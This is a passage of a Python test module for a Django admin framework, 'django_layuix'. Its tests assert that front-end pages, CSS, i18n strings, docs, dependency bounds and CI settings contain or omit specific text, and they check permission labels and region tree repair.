        self.assertIn('d.display_status === 2', page)
        self.assertIn("'token.expired'", page)

    def test_api_messages_translate_to_english(self):
        root = Path(__file__).resolve().parents[2]
        from django.utils.translation import gettext_lazy as _, override
        from .views import error_response

        with override('en'):
            self.assertEqual(str(_('无权限')), 'Permission denied')
            response = error_response(_('记录不存在'), 404)
            self.assertIn('Record not found', response.content.decode('utf-8'))

        for name in (
            'ops/views.py', 'rbac/views.py', 'rbac/permission_catalog_views.py',
            'rbac/dictionary_views.py', 'rbac/data_admin_views.py',
        ):
            source = (root / 'django_layuix' / name).read_text(encoding='utf-8-sig')
            self.assertIn(
                'from django.utils.translation import gettext_lazy as _', source
            )
            self.assertNotRegex(
                source, r"error_response\(\s*['\"][^'\"]*[\u4e00-\u9fff]"
            )

    def test_high_contrast_theme_is_registered(self):
        root = Path(__file__).resolve().parents[2]
        from .themes import (
            get_all_themes, get_display_theme, get_theme_names,
            is_dark_mode, normalize_theme,
        )

        self.assertIn('高对比度', get_theme_names())
        self.assertTrue(any(theme.get('mode') == 'high-contrast' for theme in get_all_themes()))
        self.assertEqual(normalize_theme('high-contrast'), '高对比度')
        self.assertEqual(get_display_theme('高对比度'), 'high-contrast')
        self.assertFalse(is_dark_mode('高对比度'))

        css = (root / 'django_layuix/static/layui/css/high-contrast.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('html[data-theme-mode="high-contrast"]', css)
        self.assertIn('outline: 3px solid #ffff00', css)
        admin_css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('html[data-theme-mode="high-contrast"]', admin_css)
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'high-contrast'", common)
        index = (root / 'django_layuix/templates/admin/index.html').read_text(
            encoding='utf-8'
        )
        self.assertIn("var modes = ['light', 'dark', 'high-contrast'];", index)

    def test_authoritative_docs_use_current_layout_defaults(self):
        root = Path(__file__).resolve().parents[2]
        frontend = (root / 'docs/FRONTEND_COMPONENT_GUIDE.md').read_text(
            encoding='utf-8'
        )
        self.assertIn("高度：`LayuiUI.listHeight()`，当前标准 `full-170`", frontend)
        self.assertIn('分页：10 / 20 / 30 / 50 / 100，默认 10', frontend)
        dictionary = (root / 'docs/DATA_DICTIONARY_GUIDE.md').read_text(
            encoding='utf-8'
        )
        self.assertIn('已纳入统一数据管理模块', dictionary)
        index = (root / 'docs/DOCS_INDEX.md').read_text(encoding='utf-8-sig')
        self.assertIn('历史评审、旧版升级说明、过期快速上手与路线图文档已删除', index)

    def test_compatibility_dependencies_are_bounded(self):
        root = Path(__file__).resolve().parents[2]
        pyproject = (root / 'pyproject.toml').read_text(encoding='utf-8')
        self.assertIn('"Django>=4.2,<7"', pyproject)
        self.assertIn('"channels>=4.0"', pyproject)
        self.assertIn('"daphne>=4.0"', pyproject)
        from django_layuix.ops.apps import OpsConfig

        self.assertIn('channels>=4.0', OpsConfig.plugin_dependencies)
        self.assertIn('daphne>=4.0', OpsConfig.plugin_dependencies)
        self.assertIn('paramiko>=2.0', OpsConfig.plugin_dependencies)
        self.assertIn('arq>=0.26', OpsConfig.plugin_dependencies)
        self.assertIn("openai>=1.0; python_version >= '3.10'", pyproject)
        compatibility = (root / 'docs/COMPATIBILITY.md').read_text(
            encoding='utf-8'
        )
        self.assertIn('`Django>=4.2,<7`', compatibility)
        self.assertIn("python_version >= '3.10'", compatibility)
        self.assertIn('channels', compatibility)

    def test_ci_covers_python_3_9_to_3_14(self):
        root = Path(__file__).resolve().parents[2]
        workflow = (root / '.github/workflows/release.yml').read_text(encoding='utf-8')
        self.assertNotIn('python: "3.8"', workflow)
        self.assertIn('python: "3.9"', workflow)
        self.assertIn('python: "3.14"', workflow)
        self.assertIn('image: "python:3.9"', workflow)
        self.assertIn('container: ${{ matrix.image }}', workflow)
        self.assertIn('django: "Django>=4.2,<5.0"', workflow)
        self.assertIn(
            '- python: "3.14"\n'
            '            image: "python:3.14"\n'
            '            deps: "all"\n'
            '            django: ""',
            workflow,
        )
        self.assertIn('python -m pip install -e ".[test]" "${{ matrix.django }}"', workflow)
        self.assertIn('python -m pip install -e ".[all,test]"', workflow)
        pyproject = (root / 'pyproject.toml').read_text(encoding='utf-8')
        self.assertIn('requires = ["setuptools>=82.0", "wheel"]', pyproject)
        self.assertIn('requires-python = ">=3.9"', pyproject)
        self.assertNotIn('"Programming Language :: Python :: 3.8"', pyproject)
        self.assertIn('"Programming Language :: Python :: 3.14"', pyproject)
        self.assertIn('"Framework :: Django :: 6.1"', pyproject)
        compatibility = (root / 'docs/COMPATIBILITY.md').read_text(encoding='utf-8')
        self.assertIn('CI 实际验证：Python 3.9–3.14', compatibility)

    def test_list_page_heights_use_standard_helper(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("var STANDARD_LIST_HEIGHT = 'full-170'", common)
        self.assertIn('listHeight: getStandardListHeight', common)

        pages = root / 'django_layuix/static/layui/pages'
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            self.assertNotIn("'full-", source)

    def test_table_uses_official_laypage_and_raw_action_html(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('settings.escape = settings.escape !== false', common)
        self.assertIn('hasPerm: hasPagePermission', common)
        self.assertIn('text-align: right;', css)
        self.assertIn('layui-laypage input[type="text"]', css)
        self.assertIn("layout: ['count', 'prev', 'page', 'next', 'skip', 'limit']", common)
        self.assertNotIn("window.t('common.prevPage')", common)
        self.assertIn('height: 26px;', css)
        self.assertIn('height: 18px;', css)
        self.assertIn('.layui-form-switch:not(.control-exempt):not([data-control-exempt]) > div', css)
        self.assertNotIn('.layui-table-page .layui-laypage {', css)
        self.assertNotIn('.layui-table-page .layui-laypage *', css)

        pages = root / 'django_layuix/static/layui/pages'
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            if 'LayuiUI.rowActions' in source:
                self.assertTrue(
                    '{{- LayuiUI.rowActions' in source
                    or 'return LayuiUI.rowActions(' in source,
                    page.name,
                )
                self.assertNotIn('{{= LayuiUI.rowActions', source, page.name)
                self.assertNotIn('layui.$.inArray(', source, page.name)

        user = (root / 'django_layuix/static/layui/pages/user.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("lay-text=\"' + t('common.enable') + '|' + t('common.disable') + '\"", user)
        self.assertNotIn("lay-text=\"' + t('user.enabled') + '|' + t('user.disabled') + '\"", user)
        operate_tpl = re.search(
            r'<script type="text/html" id="operateTpl">(.*?)</script>',
            user,
            re.S,
        )
        self.assertIsNotNone(operate_tpl)
        self.assertNotIn('btn-disabled', operate_tpl.group(1))

        menu = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("label: t('common.add')", menu)
        self.assertIn("title: t('menu.addChild')", menu)
        self.assertNotIn("label: t('menu.addChild')", menu)
        self.assertIn('LayuiUI.iconPicker({', menu)
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('class="ui-icon-item', common)
        self.assertIn('Math.min(520, window.innerHeight - 80)', common)
        self.assertNotIn('max-height:350px;overflow-y:auto', menu)
        self.assertIn('var isAddChild = !!(menuData && menuData._parentId);', menu)
        self.assertIn("isAddChild ? t('menu.addChild')", menu)
        self.assertIn('var excludeId = isEdit ? menuData.id : null;', menu)
        self.assertIn('openMenuForm({_parentId: data.id, _parentType: data.menu_type});', menu)
        self.assertIn("parseInt(menuData._parentType, 10) || 1", menu)
        self.assertIn('menu_type: defaultType', menu)
        self.assertIn(
            "var formFilter = 'menuForm_' + Date.now() + '_' + Math.floor(Math.random() * 1000);",
            menu,
        )
        self.assertIn("layero.find('form').attr('lay-filter', formFilter);", menu)
        self.assertIn('form.val(formFilter, {', menu)
        self.assertIn(
            'layero.find(\'select[name="parent_id"]\').val(String(menuData._parentId));',
            menu,
        )
        self.assertIn('String(item.id) === String(excludeId)', menu)
        self.assertIn('escapeHtml(title)', common)
        self.assertIn("overflow: 'auto', overflowX: 'hidden'", common)

    def test_login_inputs_exempt_from_global_controls(self):
        root = Path(__file__).resolve().parents[2]
        login = (root / 'django_layuix/templates/admin/login.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('id="id_username"', login)
        self.assertIn('id="id_password"', login)
        self.assertEqual(login.count('data-control-exempt'), 2)

    def test_copy_role_description_replaces_placeholder(self):
        root = Path(__file__).resolve().parents[2]
        role = (root / 'django_layuix/static/layui/pages/role.html').read_text(
            encoding='utf-8-sig'
        )
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("description: t('role.copy.from', [roleData.name])", role)
        self.assertNotIn("t('role.copy.from') + ' ' + roleData.name", role)
        self.assertIn("'role.copy.from': '复制自角色「{0}」'", i18n)

    def test_log_analysis_page_permission_registered(self):
        from .permission_registry import PAGE_PERMISSIONS

        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        path = '/static/layui/pages/log-analysis.html'
        self.assertEqual(PAGE_PERMISSIONS[path], 'server:view_log')
        self.assertIn("'%s': 'server:view_log'" % path, common)

    def test_dictionary_options_hint_removed(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/dict.html').read_text(
            encoding='utf-8-sig'
        )
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('dict.optionsHint', page)
        self.assertNotIn('dict.optionsHint', i18n)
        self.assertNotIn('/dictionaries/options/<code>/', i18n)

    def test_row_action_events_are_preserved(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        expected = {
            'user.html': {'edit', 'positionHistory', 'resetPwd', 'del'},
            'role.html': {'view', 'grant', 'edit'},
            'menu.html': {'addChild', 'edit', 'del'},
            'server.html': {'view', 'edit', 'log', 'terminal', 'del'},
            'config.html': {'view', 'edit', 'del'},
            'ai-capabilities.html': {'view', 'edit', 'test', 'setDefault', 'del'},
            'dept.html': {'addChild', 'edit', 'delete'},
            'region.html': {'addChild', 'edit', 'delete'},
            'position.html': {'edit', 'delete'},
            'member-level.html': {'edit', 'delete'},
            'dict.html': {'edit', 'delete'},
            'permission.html': {'toggle', 'deleteButton'},
            'log.html': {'view'},
        }
        for page_name, events in expected.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            found = set()
            for match in re.finditer(
                r'<script type="text/html" id="([^"]+)">(.*?)</script>',
                source,
                re.S,
            ):
                if not any(key in match.group(1).lower() for key in ('operate', 'tool', 'action')):
                    continue
                body = match.group(2)
                found.update(re.findall(r"lay-event=['\"]([^'\"]+)['\"]", body))
                found.update(re.findall(r"event: '([^']+)'", body))
            self.assertTrue(events.issubset(found), '%s missing %s' % (
                page_name, sorted(events - found)
            ))

        role = (pages / 'role.html').read_text(encoding='utf-8-sig')
        for action in ('permissions', 'copy', 'del'):
            self.assertIn("'%s'" % action, role)

    def test_log_analysis_layout_and_content_rendering(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/log-analysis.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('grid-template-columns: repeat(2, minmax(0, 1fr))', page)
        self.assertIn('@media (max-width: 768px)', page)
        self.assertNotIn('@media (max-width: 900px)', page)
        self.assertIn('res.code === 200 || res.code === 0', page)
        self.assertIn('data.content || data.output', page)
        self.assertIn('width: auto !important;', page)
        self.assertIn('white-space: nowrap;', page)
        self.assertIn('.log-analysis-toolbar .layui-form-label.w-50', page)
        self.assertIn("sessionStorage.getItem('layuix_log_analysis_return_url')", page)
        self.assertIn('window.parent.closeTab(tabUrl, {restorePrevious: true});', page)
        self.assertIn(".replace(/([?&])_v=[^&]*&?/, '$1')", page)
        self.assertIn('window.history.back();', page)
        self.assertIn('window.location.href = fallbackUrl;', page)
        index_template = (root / 'django_layuix/templates/admin/index.html').read_text(
            encoding='utf-8'
        )
        self.assertIn('var previousActiveTabUrl =', index_template)
        self.assertIn('function closeTab(url, options)', index_template)
        self.assertIn('settings.restorePrevious && previousActiveTabUrl', index_template)

    def test_permission_catalog_uses_readable_menu_names(self):
        from .models import Menu
        from .permission_registry import permission_label, register_page_permissions

        self.assertEqual(permission_label('ai_config:view'), 'AI 配置-查看')
        self.assertEqual(permission_label('ai_config:view', 'en'), 'AI Config-View')
        register_page_permissions()
        row = Menu.objects.filter(
            plugin_key='permission_catalog', permission='ai_config:view'
        ).first()
        self.assertIsNotNone(row)
        self.assertEqual(row.name, 'AI 配置-查看')
        self.assertEqual(row.name_en, 'AI Config-View')
        self.assertNotIn(':', row.name)

    def test_repair_permission_menu_names(self):
        from .models import Menu
        from .permission_registry import repair_permission_menu_names

        menu = Menu.objects.create(
            name='ai_config:view',
            permission='ai_config:view',
            plugin_key='permission_catalog',
        )
        updated = repair_permission_menu_names()
        menu.refresh_from_db()
        self.assertGreaterEqual(updated, 1)
        self.assertEqual(menu.name, 'AI 配置-查看')
        self.assertEqual(menu.name_en, 'AI Config-View')

    def test_log_analysis_manual_query_and_bounded_height(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/log-analysis.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('else if (!context || !context.content) queryLog();', page)
        self.assertIn('height: calc(100vh - 180px)', page)
        self.assertIn('min-height: 720px', page)
        self.assertIn('max-height: 960px', page)
        self.assertNotIn('.log-analysis-grid > .pc-panel { display: flex; flex-direction: column; min-height: 0; height: 100%; }', page)
        self.assertIn('<header class="pc-page-head">', page)
        self.assertIn('class="pc-head-copy"', page)
        self.assertNotIn('layui-icon', page)
        self.assertIn(
            '.log-analysis-toolbar form { display: flex; flex-wrap: nowrap;',
            page,
        )
        self.assertIn(
            '.log-analysis-toolbar .search-actions { flex: 0 0 auto;',
            page,
        )
        for token in (
            'function inlineMarkdown(value)',
            '<div class="ai-md-table-wrap"><table class="ai-md-table">',
            'white-space: pre; word-break: normal;',
            'ai-truncated-hint',
            'payload.input_truncated',
            'payload.output_truncated',
            'id="analysisSkillSelect"',
            'function loadAnalysisSkills()',
            "skill_id: $('#analysisSkillSelect').val() || undefined",
            'aria-live="polite"',
            "attr('aria-busy', 'true')",
            '@media (max-width: 1100px)',
        ):
            with self.subTest(token=token):
                self.assertIn(token, page)
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn(
            '.pc-page-head {\n    display: flex;\n    flex-wrap: wrap;\n'
            '    align-items: flex-end;\n    justify-content: space-between;',
            css,
        )

    def test_switches_have_hover_hints(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'common.switchHint': '点击切换启用/禁用状态'", i18n)
        self.assertIn("'server.log.autoRefreshHint': '启用后每 5 秒自动刷新一次日志'", i18n)
        self.assertIn("'server.log.keywordPlaceholder': '输入关键字定位日志'", i18n)
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('function syncSwitchHints(root)', common_js)
        for page_name in ('ai-capabilities.html', 'user.html', 'role.html', 'scope.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('data-hint=', source, page_name)
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            for line in source.splitlines():
                if 'lay-skin="switch"' in line or 'lay-skin=\\"switch\\"' in line:
                    # AI 能力页的 Skill/MCP 开关沿用 Layui 原生 title 提示。
                    if page.name == 'ai-capabilities.html' and 'title="停用后不参与能力调用"' in line:
                        continue
                    self.assertNotIn('title=', line, page.name)
        ai = (pages / 'ai-capabilities.html').read_text(encoding='utf-8-sig')
        self.assertIn("data-hint=\"{{ t('ai.setDefaultHint') }}\"", ai)
        log_page = (pages / 'log-analysis.html').read_text(encoding='utf-8-sig')
        self.assertNotIn('auto_refresh', log_page)
        self.assertNotIn('refreshTimer', log_page)
        self.assertIn('id="logKeyword"', log_page)
        self.assertIn('id="logKeywordPrev"', log_page)
        self.assertIn('id="logKeywordNext"', log_page)
        self.assertIn('id="logKeywordCount"', log_page)
        self.assertIn('function gotoMatch(step)', log_page)
        self.assertIn('function renderLogContent()', log_page)
        self.assertIn("t('server.ai.emptyHint')", log_page)
        self.assertIn("'server.ai.emptyHint': '请先查询日志，再点击「AI 日志分析」'", i18n)

        for page_name in ('dept.html', 'region.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn("label: t('common.add')", source, page_name)
            self.assertIn("title: t('data.addChild')", source, page_name)

    def test_tester_field_is_removed(self):
        from .models import UserProfile

        root = Path(__file__).resolve().parents[2]
        self.assertNotIn('is_tester', [field.name for field in UserProfile._meta.fields])
        user_page = (root / 'django_layuix/static/layui/pages/user.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('is_tester', user_page)
        self.assertNotIn('user.tester', user_page)
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn("'user.tester':", i18n)
        serializer = (root / 'django_layuix/rbac/serializers.py').read_text(
            encoding='utf-8'
        )
        self.assertNotIn('is_tester', serializer)

    def test_region_extra_fields_are_removed(self):
        from .models import Region

        root = Path(__file__).resolve().parents[2]
        fields = [field.name for field in Region._meta.fields]
        for name in ('area_code', 'zip_code', 'pinyin'):
            self.assertNotIn(name, fields)
        region_page = (root / 'django_layuix/static/layui/pages/region.html').read_text(
            encoding='utf-8-sig'
        )
        for name in ('area_code', 'zip_code', 'pinyin', '区号', '邮编', '拼音'):
            self.assertNotIn(name, region_page)
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        for key in ('data.areaCode', 'data.zipCode', 'data.pinyin'):
            self.assertNotIn("'%s':" % key, i18n)

    def test_region_parent_repair(self):
        from .models import Region
        from .region_tree import derive_region_parent_code, repair_region_parents

        self.assertEqual(derive_region_parent_code('110100', 2, {'110000'}), '110000')
        self.assertEqual(derive_region_parent_code('110101', 3, {'110100'}), '110100')
        self.assertEqual(derive_region_parent_code('110101', 3, {'110000'}), '110000')
        self.assertEqual(derive_region_parent_code('110101001', 4, {'110101'}), '110101')
        self.assertEqual(derive_region_parent_code('110101001001', 5, {'110101001'}), '110101001')

        province = Region.objects.create(code='110000', name='北京市', level=1)
        city = Region.objects.create(code='110100', name='市辖区', level=2)
        district = Region.objects.create(code='110101', name='东城区', level=3)
        street = Region.objects.create(code='110101001', name='东华门街道', level=4)
        village = Region.objects.create(code='110101001001', name='多福巷社区', level=5)

        stats = repair_region_parents()
        self.assertEqual(stats['total'], 5)
        self.assertEqual(stats['changed'], 4)

        province.refresh_from_db()
        city.refresh_from_db()
        district.refresh_from_db()
        street.refresh_from_db()
        village.refresh_from_db()
        self.assertIsNone(province.parent_id)
        self.assertEqual(city.parent_id, province.pk)
        self.assertEqual(district.parent_id, city.pk)
        self.assertEqual(street.parent_id, district.pk)
        self.assertEqual(village.parent_id, street.pk)

    def test_operation_log_search_controls_have_matching_height(self):
        root = Path(__file__).resolve().parents[2]
        log_page = (root / 'django_layuix/static/layui/pages/log.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('id="btnSearch" lay-submit', log_page)
        self.assertIn('class="layui-btn layui-btn-sm control-exempt" id="btnSearch"', log_page)
        self.assertIn(
            'class="layui-btn layui-btn-sm layui-btn-primary control-exempt" id="btnReset"',
            log_page,
        )
        self.assertIn('.search-card .search-btns .layui-btn { height: 36px;', log_page)
        self.assertIn("'theme': t('log.module.theme')", log_page)
        self.assertIn('d.module_display', log_page)

    def test_menu_tree_edit_uses_full_row(self):
        root = Path(__file__).resolve().parents[2]
        menu = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('var menuTreeRows = [];', menu)
        self.assertIn('menuTreeRows = toSimpleMenuRows(treeData);', menu)
        self.assertIn('openMenuForm(fullRow || obj.data);', menu)

    def test_search_reset_refresh_buttons_are_text_only(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        text_only_ids = {
            'dept.html': ('searchDeptBtn', 'resetDeptBtn'),
            'dict.html': ('searchDictBtn', 'resetDictBtn', 'searchItemBtn', 'resetItemBtn'),
            'region.html': ('searchRegionBtn', 'resetRegionBtn'),
            'position.html': ('searchPositionBtn', 'resetPositionBtn'),
            'permission.html': ('searchPermissionBtn', 'resetPermissionBtn'),
            'member-level.html': ('searchLevelBtn', 'resetLevelBtn'),
            'menu.html': ('menuTableSearchBtn', 'menuTableResetBtn'),
        }
        for page in pages.glob('*.html'):
            source = page.read_text(encoding='utf-8-sig')
            for line in source.splitlines():
                if ('common.search' in line or 'common.reset' in line
                        or 'common.refresh' in line):
                    self.assertNotIn('layui-icon-search', line, page.name)
                    self.assertNotIn('layui-icon-refresh', line, page.name)
        for page_name, button_ids in text_only_ids.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            for button_id in button_ids:
                self.assertIn('id="%s"' % button_id, source, page_name)
            self.assertIn('{{ t(\'common.search\') }}', source, page_name)
            self.assertIn('{{ t(\'common.reset\') }}', source, page_name)

    def test_menu_tree_uses_official_tree_api(self):
        root = Path(__file__).resolve().parents[2]
        menu = (root / 'django_layuix/static/layui/pages/menu.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("id: 'menuTree'", menu)
        self.assertIn('onlyIconControl: true', menu)
        self.assertIn("tree.reload('menuTree', {data: treeOptions.data})", menu)
        self.assertIn("text: {none: t('common.noData')}", menu)
        self.assertIn('menu-tree-selected', menu)
        self.assertIn("attr('aria-expanded', !!spread)", menu)

    def test_region_copy_and_menu_tree_icons(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'data.regionDesc': '维护省、市、县区、街道、村/社区层级数据'", i18n)
        self.assertIn('Maintain province, city, district, street and village/community levels', i18n)
        menu = (pages / 'menu.html').read_text(encoding='utf-8-sig')
        self.assertIn('function setTreeNodeSpread($set, spread)', menu)
        self.assertIn('layui-icon-addition', menu)
        self.assertIn('layui-icon-subtraction', menu)
        for page_name in ('region.html', 'permission.html'):
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn('LayuiUI.standardPage({curr: 1})', source, page_name)
            self.assertNotIn('page: {curr: 1}', source, page_name)

    def test_standard_tables_stretch_to_container(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('function stretchStandardTableToContainer(view)', common)
        self.assertIn('setTimeout(stretchAllStandardTables, 0);', common)
        self.assertIn('stretchAllStandardTables: stretchAllStandardTables', common)
        self.assertIn('var STRETCH_FIELD_WEIGHTS = {', common)
        self.assertIn('level_display: 1', common)
        self.assertIn('Math.max(160, col.base * 2)', common)
        self.assertNotIn('targets: Array.prototype.slice.call(view.querySelectorAll', common)
        self.assertIn("view.querySelectorAll('.' + col.keyClass)", common)

    def test_dict_tables_use_container_height(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/dict.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("height: LayuiUI.containerTableHeight('.dict-panel-left .dict-table-host')", page)
        self.assertIn("height: LayuiUI.containerTableHeight('.dict-panel-right .dict-table-host')", page)
        self.assertNotIn('height: LayuiUI.listHeight()', page)
        self.assertNotIn("'full-", page)

    def test_standard_list_height_fills_viewport(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("var STANDARD_LIST_HEIGHT = 'full-170';", common)
        self.assertIn('settings.height = settings.height || STANDARD_LIST_HEIGHT;', common)

    def test_scope_binding_list_has_bounded_height(self):
        root = Path(__file__).resolve().parents[2]
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('#bindingList { height: 360px;', css)
        self.assertIn('overflow-y: auto', css)

    def test_list_row_actions_are_text_only(self):
        root = Path(__file__).resolve().parents[2]
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertNotIn('var icon = action.icon', common)
        self.assertIn('.ui-row-actions .layui-icon { display: none; }', css)
        self.assertIn('.layui-table-cell:has(.ui-row-actions)', css)
        expected_widths = {
            'user.html': 190,
            'server.html': 170,
            'ai-capabilities.html': 170,
            'menu.html': 170,
            'dept.html': 170,
            'region.html': 170,
            'config.html': 180,
            'role.html': 220,
            'dict.html': 160,
            'position.html': 120,
            'member-level.html': 120,
            'permission.html': 140,
            'log.html': 80,
        }
        for page_name, width in expected_widths.items():
            source = (root / 'django_layuix/static/layui/pages' / page_name).read_text(
                encoding='utf-8-sig'
            )
            self.assertIn('width: %d' % width, source, page_name)
        self.assertIn('justify-content: center', css)
        self.assertIn('width: max-content', css)

        templates = {
            'user.html': 'operateTpl',
            'role.html': 'operateTpl',
            'menu.html': 'operateTpl',
            'server.html': 'operateTpl',
            'config.html': 'operateTpl',
            'ai-capabilities.html': 'operateTpl',
            'dept.html': 'deptRowToolTpl',
            'region.html': 'regionRowToolTpl',
            'position.html': 'positionRowToolTpl',
            'member-level.html': 'levelRowToolTpl',
            'dict.html': 'dictToolTpl',
            'permission.html': 'permissionRowToolTpl',
        }
        pages = root / 'django_layuix/static/layui/pages'
        for page_name, template_id in templates.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            match = re.search(
                r'<script type="text/html" id="' + re.escape(template_id) + r'">(.*?)</script>',
                source,
                re.S,
            )
            self.assertIsNotNone(match, page_name)
            self.assertNotIn('layui-icon', match.group(1), page_name)

    def test_add_buttons_use_plain_common_add_label(self):
        root = Path(__file__).resolve().parents[2]
        pages = root / 'django_layuix/static/layui/pages'
        expected = {
            'ai-capabilities.html': "{{ t('common.add') }}",
            'config.html': "{{ t('common.add') }}",
            'dept.html': '<span data-i18n="common.add">新增</span>',
            'dict.html': '<span data-i18n="common.add">新增</span>',
            'member-level.html': '<span data-i18n="common.add">新增</span>',
            'menu.html': "{{ t('common.add') }}",
            'permission.html': "{{ t('common.add') }}",
            'position.html': '<span data-i18n="common.add">新增</span>',
            'region.html': '<span data-i18n="common.add">新增</span>',
            'user.html': "{{ t('common.add') }}",
            'server.html': "{{ t('common.add') }}",
            'role.html': "{{ t('common.add') }}",
        }
        for page_name, button in expected.items():
            source = (pages / page_name).read_text(encoding='utf-8-sig')
            self.assertIn(button, source, page_name)

        old_fragments = [
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('ai.addConfig') }}",
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('config.add') }}",
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="data.addDepartment">新增部门</span>',
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="dict.addDictionary">新增字典</span>',
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="dict.addItem">新增字典项</span>',
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="data.addMemberLevel">新增等级</span>',
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('menu.addTop') }}",
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('permission.addButton') }}",
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="data.addPosition">新增岗位</span>',
            '<i class="layui-icon layui-icon-add-1"></i> <span data-i18n="data.addRegion">新增地区</span>',
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('user.addForm.title') }}",
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('server.addForm.title') }}",
            "<i class=\"layui-icon layui-icon-add-1\"></i> {{ t('common.add') + t('role.title') }}",
        ]
        all_sources = ''.join(
            (pages / page_name).read_text(encoding='utf-8-sig')
            for page_name in expected
        )
        for fragment in old_fragments:
            self.assertNotIn(fragment, all_sources, fragment)

        css = (root / 'django_layuix/static/layui/css/admin.css').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn(
            '.layui-table-cell:has(.ui-row-actions) { display: flex; align-items: center;',
            css,
        )

    def test_dictionary_reset_renders_selects_and_status_toggle(self):
        from .models import Dictionary

        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/dict.html').read_text(
            encoding='utf-8-sig'
        )
        reset_block = re.search(
            r"\$\('#resetDictBtn'\)\.on\('click', function \(\) \{(.*?)\}\);",
            source,
            re.S,
        )
        self.assertIsNotNone(reset_block)
        self.assertIn("$('#dictKeyword').val('');", reset_block.group(1))
        self.assertIn("$('#dictStatus').val('');", reset_block.group(1))
        self.assertIn("form.render('select');", reset_block.group(1))
        self.assertIn("event: 'toggleStatus'", source)
        self.assertIn("t('common.disable')", source)
        self.assertIn("t('common.enable')", source)
        self.assertIn("obj.event === 'toggleStatus'", source)
        self.assertIn("'/admin/api/rbac/dictionaries/' + obj.data.id + '/'", source)
